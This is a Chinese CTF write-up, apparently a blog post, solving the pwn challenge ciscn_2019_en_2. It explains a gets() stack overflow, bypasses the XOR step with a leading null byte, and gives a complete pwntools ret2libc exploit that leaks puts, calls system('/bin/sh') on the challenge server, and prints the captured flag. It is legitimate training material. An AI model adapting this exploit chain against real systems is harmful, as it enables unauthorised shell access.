---
title: ciscn_2019_en_2 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2libc
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 11:05:00
---


# ciscn_2019_en_2 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | CISCN 2019 初赛（en_2，英文版） |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | 2.27-3ubuntu1（Ubuntu 18） |
| 远端 | `a454f1124feb556442429968.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

`encrypt()` 与 `ciscn_2019_c_1` 结构一致：`gets(s)` 写到 `rbp-0x50`，偏移 **0x58** 覆盖返回地址。

两题的区别只在这一段"加密"的异或常量：

```c
if (s[x] > 47 && s[x] <= 57)   s[x] ^= 0x0C;   // 数字
else if (s[x] > 64 && s[x] <= 90) s[x] ^= 0x0D; // 大写字母
else if (s[x] > 96 && s[x] <= 122) s[x] ^= 0x0E; // 小写字母
```

`ciscn_2019_c_1` 是 `0x0F / 0x0E / 0x0D`，本题是 `0x0C / 0x0D / 0x0E`。**payload 里的地址字节一样会被改坏**。

循环条件仍然是 `x < strlen(s)`：首字节发 `\x00`，`strlen(s)` 返回 0，整个 payload 原样写进栈，异或循环不执行。

## 0x02 利用思路

两轮 `encrypt()`，与 `ciscn_2019_c_1` 相同：

1. `pop rdi; ret` → `puts@got` → `puts@plt` → `main`，泄露 libc。
2. 泄露值减 `puts` 偏移（`0x809c0`）得基址，远程 `puts` 低 12 位是 `0x9c0`，对应 2.27-3ubuntu1。
3. 第二轮 `ret` → `pop rdi` → `/bin/sh` → `system`。多垫的 `ret` 用于 16 字节对齐，Ubuntu 18.04 的 `system` 缺它会崩在 `movaps`。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='amd64', os='linux', log_level='info')
e = ELF('./pwn')
libc = ELF('./libc.so.6')          # 2.27-3ubuntu1

io = remote('a454f1124feb556442429968.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='a454f1124feb556442429968.tcp-ctf2.dasctf.com')

POP_RDI = 0x400c83
RET = 0x4006b9


def encrypt(payload):
    io.sendlineafter(b'Input your choice!', b'1')
    io.sendlineafter(b'Input your Plaintext to be encrypted', payload)


# ---------- 第一轮：泄露 puts，回 main ----------
encrypt(b'\x00' + b'A' * 0x57 + p64(POP_RDI) + p64(e.got['puts'])
        + p64(e.plt['puts']) + p64(e.symbols['main']))

io.recvuntil(b'Ciphertext\n\n')
puts_leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = puts_leak - libc.symbols['puts']

# ---------- 第二轮：system("/bin/sh") ----------
binsh = libc_base + next(libc.search(b'/bin/sh'))
system = libc_base + libc.symbols['system']

encrypt(b'\x00' + b'A' * 0x57 + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(system))
io.recvuntil(b'Ciphertext\n')

io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{cc9e479c-8a92-435e-8ee7-e7942f2d8595}
```

## 0x05 小结

和 `ciscn_2019_c_1` 是同一套代码的英文版，异或常量各差 1。用 `\x00` 开头绕开加密后，两题的 EXP 完全可以互换，只有远端地址和 libc 版本需要确认。
